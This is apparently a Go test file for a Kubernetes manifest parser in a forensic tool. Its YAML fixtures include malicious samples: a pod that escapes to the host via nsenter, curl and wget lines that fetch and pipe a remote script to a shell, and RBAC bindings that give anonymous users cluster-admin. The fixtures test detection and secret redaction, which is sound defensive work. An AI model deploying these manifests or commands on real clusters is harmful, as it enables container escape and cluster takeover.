package k8smanifest

import (
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func writeTempYAML(t *testing.T, name, content string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		t.Fatalf("write temp yaml: %v", err)
	}
	return p
}

func TestMetadataAndDetect(t *testing.T) {
	p := New()
	if p.Name() != "k8smanifest@1" {
		t.Fatalf("Name() = %q, want k8smanifest@1", p.Name())
	}
	if p.ArtifactType() != model.ArtifactK8sManifest {
		t.Fatalf("ArtifactType() = %q, want %q", p.ArtifactType(), model.ArtifactK8sManifest)
	}

	wantMatch := []string{
		"pods.yaml",
		"cluster/rbac.yml",
		"K8S/DEPLOYMENTS.YAML",
		`evidence\k8s\Secrets.YML`,
	}
	for _, rel := range wantMatch {
		if !p.Detect(rel) {
			t.Errorf("Detect(%q) = false, want true", rel)
		}
	}

	wantReject := []string{
		"",
		"/",
		"pods.json",
		"audit.log",
		"deploy.yaml.bak",
		"._pods.yaml",
		"subdir/",
	}
	for _, rel := range wantReject {
		if p.Detect(rel) {
			t.Errorf("Detect(%q) = true, want false", rel)
		}
	}
}

func TestConfirmAndDetectContent(t *testing.T) {
	p := New()

	accept := map[string]string{
		"kubectl_list_format": `apiVersion: v1
items:
- apiVersion: v1
  kind: Pod
  metadata:
    creationTimestamp: "2024-08-16T13:38:12Z"
    name: web-0
    namespace: default
`,
		"kubectl_empty_list": `apiVersion: v1
items: []
kind: List
metadata:
  resourceVersion: ""
`,
		"single_pod": `apiVersion: v1
kind: Pod
metadata:
  name: test-pod
`,
		"leading_comments_and_sep": `# Exported during IR triage
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: api
`,
		"quoted_apiversion": `apiVersion: "rbac.authorization.k8s.io/v1"
kind: "ClusterRole"
`,
	}

	for name, sample := range accept {
		hdr := []byte(sample)
		if !p.ConfirmContent(hdr) {
			t.Errorf("ConfirmContent(%s) = false, want true", name)
		}
		if !p.DetectContent(hdr) {
			t.Errorf("DetectContent(%s) = false, want true", name)
		}
	}

	reject := map[string]string{
		"docker_compose": `version: "3.9"
services:
  web:
    image: nginx:latest
    ports:
      - "80:80"
`,
		"github_actions": `name: CI
on:
  push:
    branches: [main]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
`,
		"ansible_playbook": `- hosts: webservers
  become: yes
  tasks:
    - name: ensure nginx installed
      apt:
        name: nginx
        state: present
`,
		"tracefall_custom_rule": `id: custom_suspicious_exec
name: Suspicious Execution
severity: high
match:
  event_type: process_create
`,
		"helm_chart_yaml": `apiVersion: v2
name: my-app
description: A Helm chart for Kubernetes
type: application
version: 0.1.0
appVersion: "1.16.0"
`,
		"k8s_audit_json": `{"kind":"Event","apiVersion":"audit.k8s.io/v1","verb":"create","auditID":"abc-123"}`,
		"xml_file":       `<?xml version="1.0"?><root><apiVersion>v1</apiVersion></root>`,
		"binary_nul":     "apiVersion: v1\x00\nkind: Pod\n",
		"empty":          "",
		"comment_only":   "# apiVersion: v1\n# kind: Pod\n",
	}

	for name, sample := range reject {
		hdr := []byte(sample)
		if p.ConfirmContent(hdr) {
			t.Errorf("ConfirmContent(%s) = true, want false", name)
		}
		if p.DetectContent(hdr) {
			t.Errorf("DetectContent(%s) = true, want false", name)
		}
	}
}

func TestPodListEscapeAndBenign(t *testing.T) {
	yamlDoc := `apiVersion: v1
items:
- apiVersion: v1
  kind: Pod
  metadata:
    creationTimestamp: "2024-08-16T13:38:12Z"
    name: node-escape-pod
    namespace: ""
  spec:
    serviceAccountName: cluster-deployer
    automountServiceAccountToken: true
    nodeName: worker-node-01
    hostPID: true
    hostNetwork: true
    hostIPC: true
    securityContext:
      runAsUser: 0
    initContainers:
    - name: stage-init
      image: busybox:1.36
      command: ["/bin/sh", "-c"]
      args: ["wget --header 'Authorization: Bearer SUPER_SECRET_BEARER_999' http://198.51.100.10/p.sh"]
      securityContext:
        allowPrivilegeEscalation: true
        capabilities:
          add:
          - NET_ADMIN
      env:
      - name: INIT_TOKEN
        value: "NEVER_LEAK_INIT_ENV_VAL_12345"
    containers:
    - name: escape-shell
      image: alpine:3.19
      command:
      - nsenter
      args:
      - --target
      - "1"
      - --mount
      - --pid
      - --password=InlineSecretPassword42
      - sh
      securityContext:
        privileged: true
        capabilities:
          add:
          - SYS_ADMIN
          - NET_ADMIN
      env:
      - name: AWS_SECRET_ACCESS_KEY
        value: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
      - name: DB_USER
        value: "admin"
    ephemeralContainers:
    - name: debug-ephem
      image: nicolaka/netshoot:latest
      securityContext:
        capabilities:
          add: ["SYS_PTRACE"]
    volumes:
    - name: host-root
      hostPath:
        path: /
        type: ""
    - name: docker-sock
      hostPath:
        path: /var/run/docker.sock
    - name: empty
      emptyDir: {}
- apiVersion: v1
  kind: Pod
  metadata:
    creationTimestamp: "2024-08-15T10:00:00Z"
    name: coredns-5d78c9869d-abcde
    namespace: kube-system
  spec:
    serviceAccountName: coredns
    automountServiceAccountToken: false
    nodeName: control-plane-01
    containers:
    - name: coredns
      image: registry.k8s.io/coredns/coredns:v1.11.1
      args: ["-conf", "/etc/coredns/Corefile"]
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        runAsUser: 1000
kind: List
metadata:
  resourceVersion: "12345"
`

	path := writeTempYAML(t, "pods.yaml", yamlDoc)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse() error = %v", err)
	}
	if len(res.Events) != 2 || len(res.Raw) != 2 {
		t.Fatalf("got %d events / %d raw, want 2 / 2", len(res.Events), len(res.Raw))
	}

	// Verify escape pod (Event 0)
	ev0 := res.Events[0]
	if ev0.EventType != model.EventK8sManifest || ev0.ArtifactType != model.ArtifactK8sManifest {
		t.Fatalf("unexpected event/artifact type: %q / %q", ev0.EventType, ev0.ArtifactType)
	}
	if ev0.FilePath != "pods.yaml" {
		t.Errorf("FilePath = %q, want pods.yaml", ev0.FilePath)
	}
	wantTS := time.Date(2024, 8, 16, 13, 38, 12, 0, time.UTC)
	if !ev0.Timestamp.Equal(wantTS) {
		t.Errorf("Timestamp = %v, want %v", ev0.Timestamp, wantTS)
	}

	checks0 := map[string]string{
		"k8s_kind":                   "Pod",
		"k8s_name":                   "node-escape-pod",
		"k8s_namespace":              "default",
		"k8s_api_version":            "v1",
		"service_account":            "cluster-deployer",
		"automount_sa_token":         "true",
		"node_name":                  "worker-node-01",
		"pod_host_pid":               "true",
		"pod_host_network":           "true",
		"pod_host_ipc":               "true",
		"pod_privileged":             "true",
		"allow_privilege_escalation": "true",
		"run_as_root":                "true",
		"capabilities_add":           "SYS_ADMIN,NET_ADMIN,SYS_PTRACE",
		"host_paths":                 "/,/var/run/docker.sock",
		"images":                     "alpine:3.19,busybox:1.36,nicolaka/netshoot:latest",
		"container_names":            "escape-shell,stage-init,debug-ephem",
		"env_names":                  "AWS_SECRET_ACCESS_KEY,DB_USER,INIT_TOKEN",
	}
	for k, want := range checks0 {
		if got := ev0.Extra[k]; got != want {
			t.Errorf("ev0.Extra[%q] = %q, want %q", k, got, want)
		}
	}

	// Verify command extraction & secret redaction
	if ev0.CommandLine == "" || ev0.CommandLine != ev0.Extra["commands"] {
		t.Fatalf("CommandLine (%q) and Extra[commands] (%q) mismatch or empty", ev0.CommandLine, ev0.Extra["commands"])
	}
	if !strings.Contains(ev0.CommandLine, "nsenter --target 1 --mount --pid") {
		t.Errorf("CommandLine missing nsenter command: %q", ev0.CommandLine)
	}
	for _, secretVal := range []string{
		"SUPER_SECRET_BEARER_999",
		"InlineSecretPassword42",
		"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
		"NEVER_LEAK_INIT_ENV_VAL_12345",
	} {
		assertNoSecretLeak(t, ev0, res.Raw[0], secretVal)
	}

	// Verify benign coredns pod (Event 1)
	ev1 := res.Events[1]
	if ev1.Extra["k8s_name"] != "coredns-5d78c9869d-abcde" || ev1.Extra["k8s_namespace"] != "kube-system" {
		t.Errorf("ev1 identity = %q/%q", ev1.Extra["k8s_namespace"], ev1.Extra["k8s_name"])
	}
	if ev1.Extra["automount_sa_token"] != "false" {
		t.Errorf("ev1 automount_sa_token = %q, want false", ev1.Extra["automount_sa_token"])
	}
	for _, absent := range []string{
		"pod_privileged", "pod_host_pid", "pod_host_network", "pod_host_ipc",
		"allow_privilege_escalation", "run_as_root", "host_paths", "capabilities_add",
	} {
		if got := ev1.Extra[absent]; got != "" {
			t.Errorf("benign pod unexpectedly set Extra[%q] = %q", absent, got)
		}
	}
}

func TestNestedWorkloadTemplates(t *testing.T) {
	yamlDoc := `apiVersion: apps/v1
kind: Deployment
metadata:
  name: web-deploy
  namespace: prod
spec:
  replicas: 2
  template:
    spec:
      serviceAccount: legacy-sa
      containers:
      - name: web
        image: nginx:1.25
        securityContext:
          runAsUser: 0
---
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: node-agent
  namespace: kube-system
spec:
  template:
    spec:
      hostPID: true
      hostNetwork: true
      containers:
      - name: agent
        image: evil/implant:v1
        securityContext:
          privileged: true
          capabilities:
            add: ["ALL"]
      volumes:
      - name: etc-host
        hostPath:
          path: /etc
---
apiVersion: batch/v1
kind: CronJob
metadata:
  name: persist-cron
  namespace: default
spec:
  schedule: "*/5 * * * *"
  jobTemplate:
    spec:
      template:
        spec:
          serviceAccountName: cron-sa
          containers:
          - name: runner
            image: curlimages/curl:8.5.0
            command: ["/bin/sh", "-c", "curl -s http://198.51.100.5/beacon | sh"]
            securityContext:
              allowPrivilegeEscalation: true
          volumes:
          - name: rootfs
            hostPath:
              path: /host
`

	path := writeTempYAML(t, "workloads.yaml", yamlDoc)
	res, err := New().ParseWithContext(path, parsers.ParseContext{EvidencePath: "k8s/workloads.yaml"})
	if err != nil {
		t.Fatalf("ParseWithContext() error = %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3", len(res.Events))
	}

	// Deployment
	dep := res.Events[0]
	if dep.FilePath != "k8s/workloads.yaml" {
		t.Errorf("FilePath = %q, want k8s/workloads.yaml", dep.FilePath)
	}
	if dep.Extra["k8s_kind"] != "Deployment" || dep.Extra["service_account"] != "legacy-sa" || dep.Extra["run_as_root"] != "true" {
		t.Errorf("Deployment extra mismatch: %+v", dep.Extra)
	}
	if !dep.Timestamp.IsZero() {
		t.Errorf("expected zero timestamp when creationTimestamp absent, got %v", dep.Timestamp)
	}

	// DaemonSet
	ds := res.Events[1]
	if ds.Extra["k8s_kind"] != "DaemonSet" ||
		ds.Extra["pod_privileged"] != "true" ||
		ds.Extra["pod_host_pid"] != "true" ||
		ds.Extra["pod_host_network"] != "true" ||
		ds.Extra["capabilities_add"] != "ALL" ||
		ds.Extra["host_paths"] != "/etc" {
		t.Errorf("DaemonSet extra mismatch: %+v", ds.Extra)
	}

	// CronJob
	cj := res.Events[2]
	if cj.Extra["k8s_kind"] != "CronJob" ||
		cj.Extra["service_account"] != "cron-sa" ||
		cj.Extra["allow_privilege_escalation"] != "true" ||
		cj.Extra["host_paths"] != "/host" ||
		!strings.Contains(cj.CommandLine, "curl -s http://198.51.100.5/beacon | sh") {
		t.Errorf("CronJob extra/cmd mismatch: extra=%+v cmd=%q", cj.Extra, cj.CommandLine)
	}
	if res.Coverage == nil || res.Coverage.Undated != 3 {
		t.Errorf("Coverage.Undated = %+v, want 3", res.Coverage)
	}
}

func TestRBACRolesAndBindings(t *testing.T) {
	yamlDoc := `apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: backdoor-super-role
  creationTimestamp: "2024-09-01T08:00:00Z"
rules:
- apiGroups: [""]
  resources: ["secrets", "pods/exec"]
  verbs: ["get", "list", "create"]
- apiGroups: ["rbac.authorization.k8s.io"]
  resources: ["clusterrolebindings"]
  verbs: ["create", "patch"]
- apiGroups: ["*"]
  resources: ["*"]
  verbs: ["*", "impersonate", "escalate", "bind"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: anon-cluster-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: cluster-admin
subjects:
- kind: ServiceAccount
  name: default
  namespace: default
- kind: User
  name: system:anonymous
- kind: Group
  name: system:unauthenticated
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: pod-reader
  namespace: app
rules:
- apiGroups: [""]
  resources: ["pods"]
  verbs: ["get", "list"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: read-pods-binding
  namespace: app
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: pod-reader
subjects:
- kind: ServiceAccount
  name: reader-sa
  namespace: app
`

	path := writeTempYAML(t, "rbac.yaml", yamlDoc)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse() error = %v", err)
	}
	if len(res.Events) != 4 {
		t.Fatalf("got %d events, want 4", len(res.Events))
	}

	// ClusterRole
	cr := res.Events[0]
	if cr.Extra["k8s_kind"] != "ClusterRole" || cr.Extra["k8s_name"] != "backdoor-super-role" {
		t.Fatalf("unexpected ClusterRole identity: %+v", cr.Extra)
	}
	if cr.Extra["k8s_namespace"] != "" {
		t.Errorf("ClusterRole should have empty k8s_namespace, got %q", cr.Extra["k8s_namespace"])
	}
	if cr.Extra["rbac_wildcard"] != "true" {
		t.Errorf("rbac_wildcard = %q, want true", cr.Extra["rbac_wildcard"])
	}
	if cr.Extra["rbac_api_groups"] != "core,rbac.authorization.k8s.io,*" {
		t.Errorf("rbac_api_groups = %q", cr.Extra["rbac_api_groups"])
	}
	grants := cr.Extra["rbac_sensitive_grants"]
	for _, wantGrant := range []string{
		"secrets:get/list/watch",
		"pods/exec:create",
		"clusterrolebindings:create/patch/update",
		"wildcard:*",
		"impersonate",
		"escalate",
		"bind",
	} {
		if !strings.Contains(grants, wantGrant) {
			t.Errorf("rbac_sensitive_grants = %q, missing %q", grants, wantGrant)
		}
	}

	// ClusterRoleBinding
	crb := res.Events[1]
	if crb.Extra["k8s_namespace"] != "" {
		t.Errorf("ClusterRoleBinding should have empty k8s_namespace, got %q", crb.Extra["k8s_namespace"])
	}
	if crb.Extra["role_ref_kind"] != "ClusterRole" || crb.Extra["role_ref_name"] != "cluster-admin" {
		t.Errorf("roleRef mismatch: %+v", crb.Extra)
	}
	wantSubjects := "ServiceAccount:default/default,User:system:anonymous,Group:system:unauthenticated"
	if crb.Extra["subjects"] != wantSubjects {
		t.Errorf("subjects = %q, want %q", crb.Extra["subjects"], wantSubjects)
	}
	if crb.Extra["has_anonymous_subject"] != "true" {
		t.Errorf("has_anonymous_subject = %q, want true", crb.Extra["has_anonymous_subject"])
	}

	// Benign Role
	r := res.Events[2]
	if r.Extra["k8s_namespace"] != "app" {
		t.Errorf("Role namespace = %q, want app", r.Extra["k8s_namespace"])
	}
	if r.Extra["rbac_wildcard"] != "" || r.Extra["rbac_sensitive_grants"] != "" {
		t.Errorf("benign Role unexpectedly flagged: %+v", r.Extra)
	}

	// Benign RoleBinding
	rb := res.Events[3]
	if rb.Extra["has_anonymous_subject"] != "" {
		t.Errorf("benign RoleBinding unexpectedly flagged anonymous: %+v", rb.Extra)
	}
	if rb.Extra["subjects"] != "ServiceAccount:app/reader-sa" {
		t.Errorf("RoleBinding subjects = %q", rb.Extra["subjects"])
	}
}

func TestSecretRedactionAndConfigMap(t *testing.T) {
	// Include >32 keys in Secret to test key list cap + total count,
	// plus realistic huge base64 TLS cert, JWT token, stringData, and
	// kubectl last-applied-configuration annotation containing secrets.
	secretTokenB64 := "ZXlKaGJHY2lPaUpTVXpJMU5pSXNJbXRwWkNJNklrVk9RMUpaVUZSRlJFRk9VMFJGUkY5VFUwSlRVU0o5"
	secretPrivKey := "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLU1JSUVwQUlCQUFLQ0FRRUF4WVoxMjM0NTY3ODkw"
	secretPlain := "SuperSecretPlaintextDatabasePassword_DO_NOT_LEAK!"
	annotationSecret := "ANNOTATION_LEAK_CANARY_987654321"

	var sb strings.Builder
	sb.WriteString(`apiVersion: v1
data:
  ca.crt: |
    `)
	sb.WriteString(strings.Repeat(secretPrivKey, 200))
	sb.WriteString("\n  token: " + secretTokenB64 + "\n")
	for i := 1; i <= 35; i++ {
		fmt.Fprintf(&sb, "  key_%02d: %s\n", i, secretTokenB64)
	}
	sb.WriteString(`stringData:
  db_password: "` + secretPlain + `"
kind: Secret
metadata:
  name: prod-sa-token
  namespace: prod
  annotations:
    kubectl.kubernetes.io/last-applied-configuration: '{"apiVersion":"v1","kind":"Secret","data":{"canary":"` + annotationSecret + `"}}'
type: kubernetes.io/service-account-token
---
apiVersion: v1
kind: ConfigMap
metadata:
  name: app-config
  namespace: prod
data:
  config.yaml: |
    server:
      port: 8080
      secret_hint: CONFIGMAP_BODY_SHOULD_NOT_DUMP_TO_EXTRA
  feature_flags.json: '{"darkMode":true}'
binaryData:
  blob.bin: AAAA
`)

	path := writeTempYAML(t, "secrets.yaml", sb.String())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse() error = %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}

	secEv := res.Events[0]
	secRaw := res.Raw[0]

	if secEv.Extra["k8s_kind"] != "Secret" || secEv.Extra["secret_type"] != "kubernetes.io/service-account-token" {
		t.Fatalf("unexpected Secret metadata: %+v", secEv.Extra)
	}
	// Total keys = ca.crt + token + db_password + 35 key_NN = 38
	if secEv.Extra["data_key_count"] != "38" {
		t.Errorf("data_key_count = %q, want 38", secEv.Extra["data_key_count"])
	}
	keysList := strings.Split(secEv.Extra["data_keys"], ",")
	if len(keysList) != maxDataKeys {
		t.Errorf("len(data_keys) = %d, want %d", len(keysList), maxDataKeys)
	}
	if keysList[0] != "ca.crt" || keysList[1] != "db_password" {
		t.Errorf("data_keys not sorted as expected: %v", keysList[:4])
	}

	// CRITICAL: verify NONE of the secret values appear anywhere in Event or RawEvidence!
	for _, canary := range []string{secretTokenB64, secretPrivKey, secretPlain, annotationSecret} {
		assertNoSecretLeak(t, secEv, secRaw, canary)
	}

	// ConfigMap
	cmEv := res.Events[1]
	cmRaw := res.Raw[1]
	if cmEv.Extra["k8s_kind"] != "ConfigMap" {
		t.Fatalf("expected ConfigMap, got %q", cmEv.Extra["k8s_kind"])
	}
	if cmEv.Extra["data_key_count"] != "3" {
		t.Errorf("ConfigMap data_key_count = %q, want 3", cmEv.Extra["data_key_count"])
	}
	if cmEv.Extra["data_keys"] != "blob.bin,config.yaml,feature_flags.json" {
		t.Errorf("ConfigMap data_keys = %q", cmEv.Extra["data_keys"])
	}
	assertNoSecretLeak(t, cmEv, cmRaw, "CONFIGMAP_BODY_SHOULD_NOT_DUMP_TO_EXTRA")
}

func TestMultiDocYAMLFeaturesAndEdgeCases(t *testing.T) {
	yamlDoc := `%YAML 1.2
---
# Empty comment-only document
---
apiVersion: v1
kind: ServiceAccount
metadata:
  name: app-sa
automountServiceAccountToken: false
...
---
apiVersion: v1
kind: Service
metadata:
  name: exposed-svc
  namespace: dmz
spec:
  type: NodePort
  ports:
  - {port: 80, targetPort: 8080}
---
apiVersion: v1
kind: Pod
metadata:
  name: multiline-pod
  annotations:
    note: >-
      folded multi-line
      annotation text
    quoted: "escaped \u003cscript\u003e
      continuation line"
    plain_wrap: first part of message
      second part of message
spec:
  containers:
  - script_note: |-
      echo hello
      # comment inside block scalar
    name: app
    image: alpine:latest
    command: [
      "/bin/sh",
      "-c",
      "echo ok",
    ]
`

	path := writeTempYAML(t, "multi.yaml", yamlDoc)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse() error = %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3", len(res.Events))
	}

	if res.Events[0].Extra["k8s_kind"] != "ServiceAccount" || res.Events[0].Extra["automount_sa_token"] != "false" {
		t.Errorf("ServiceAccount mismatch: %+v", res.Events[0].Extra)
	}
	if res.Events[1].Extra["k8s_kind"] != "Service" || res.Events[1].Extra["service_type"] != "NodePort" {
		t.Errorf("Service mismatch: %+v", res.Events[1].Extra)
	}
	if res.Events[2].Extra["k8s_kind"] != "Pod" ||
		res.Events[2].Extra["container_names"] != "app" ||
		res.Events[2].CommandLine != "/bin/sh -c echo ok" {
		t.Errorf("multiline Pod mismatch: extra=%+v cmd=%q", res.Events[2].Extra, res.Events[2].CommandLine)
	}
}

func TestMalformedAndBoundedSafety(t *testing.T) {
	p := New()

	t.Run("malformed_only_no_panic", func(t *testing.T) {
		path := writeTempYAML(t, "broken.yaml", "apiVersion: \"unterminated\n\tbad_tab: [\n")
		_, err := p.Parse(path)
		if !errors.Is(err, ErrInvalidYAML) {
			t.Errorf("expected ErrInvalidYAML, got %v", err)
		}
	})

	t.Run("mixed_malformed_and_valid_multidoc", func(t *testing.T) {
		doc := `apiVersion: "unterminated
---
apiVersion: v1
kind: Pod
metadata:
  name: survivor-pod
spec:
  containers:
  - name: ok
    image: busybox
`
		path := writeTempYAML(t, "mixed.yaml", doc)
		res, err := p.Parse(path)
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		if len(res.Events) != 1 || res.Events[0].Extra["k8s_name"] != "survivor-pod" {
			t.Fatalf("expected 1 survivor event, got %+v", res.Events)
		}
		if res.Coverage == nil || res.Coverage.RecordsFailed != 1 {
			t.Errorf("expected Coverage.RecordsFailed=1, got %+v", res.Coverage)
		}
	})

	t.Run("excessive_nesting_depth_capped", func(t *testing.T) {
		var sb strings.Builder
		sb.WriteString("apiVersion: v1\nkind: Pod\nmetadata:\n  name: deep\nspec:\n")
		for i := 1; i <= 45; i++ {
			sb.WriteString(strings.Repeat("  ", i))
			fmt.Fprintf(&sb, "k%d:\n", i)
		}
		sb.WriteString(strings.Repeat("  ", 46) + "leaf: val\n")

		path := writeTempYAML(t, "deep.yaml", sb.String())
		res, err := p.Parse(path)
		if err == nil {
			t.Fatalf("expected error on depth > %d", maxYAMLDepth)
		}
		if res.Coverage == nil || !res.Coverage.LimitReached {
			t.Errorf("expected Coverage.LimitReached=true, got %+v", res.Coverage)
		}
	})

	t.Run("event_cap_5000", func(t *testing.T) {
		var sb strings.Builder
		sb.WriteString("apiVersion: v1\nitems:\n")
		for i := 0; i < maxEvents+50; i++ {
			fmt.Fprintf(&sb, "- apiVersion: v1\n  kind: ConfigMap\n  metadata:\n    name: cm-%d\n", i)
		}
		sb.WriteString("kind: List\n")

		path := writeTempYAML(t, "huge_list.yaml", sb.String())
		res, err := p.Parse(path)
		if err != nil {
			t.Fatalf("unexpected error on capped list: %v", err)
		}
		if len(res.Events) != maxEvents {
			t.Fatalf("got %d events, want cap %d", len(res.Events), maxEvents)
		}
		if res.Coverage == nil || !res.Coverage.LimitReached {
			t.Errorf("expected Coverage.LimitReached=true, got %+v", res.Coverage)
		}
	})

	t.Run("oversized_file_rejected", func(t *testing.T) {
		path := filepath.Join(t.TempDir(), "oversized.yaml")
		f, err := os.Create(path)
		if err != nil {
			t.Fatalf("create oversized file: %v", err)
		}
		// Sparse file exceeding 32 MiB ceiling.
		if err := f.Truncate(maxFileBytes + 1024); err != nil {
			_ = f.Close()
			t.Fatalf("truncate oversized file: %v", err)
		}
		_ = f.Close()

		res, err := p.Parse(path)
		if !errors.Is(err, ErrTooLarge) {
			t.Fatalf("expected ErrTooLarge, got %v", err)
		}
		if res.Coverage == nil || !res.Coverage.LimitReached {
			t.Errorf("expected Coverage.LimitReached=true, got %+v", res.Coverage)
		}
	})

	t.Run("concurrent_parse_race_free", func(t *testing.T) {
		path := writeTempYAML(t, "concurrent.yaml", "apiVersion: v1\nkind: Pod\nmetadata:\n  name: race-pod\nspec:\n  containers:\n  - name: c\n    image: alpine\n")
		var wg sync.WaitGroup
		for i := 0; i < 8; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				res, err := p.Parse(path)
				if err != nil || len(res.Events) != 1 {
					t.Errorf("concurrent Parse failed: err=%v len=%d", err, len(res.Events))
				}
			}()
		}
		wg.Wait()
	})
}

func assertNoSecretLeak(t *testing.T, ev model.Event, raw model.RawEvidence, secret string) {
	t.Helper()
	evJSON, err := json.Marshal(ev)
	if err != nil {
		t.Fatalf("marshal event: %v", err)
	}
	if strings.Contains(string(evJSON), secret) {
		t.Errorf("secret %q leaked into Event JSON: %s", secret, string(evJSON))
	}
	if strings.Contains(raw.Raw, secret) {
		t.Errorf("secret %q leaked into RawEvidence: %s", secret, raw.Raw)
	}
}
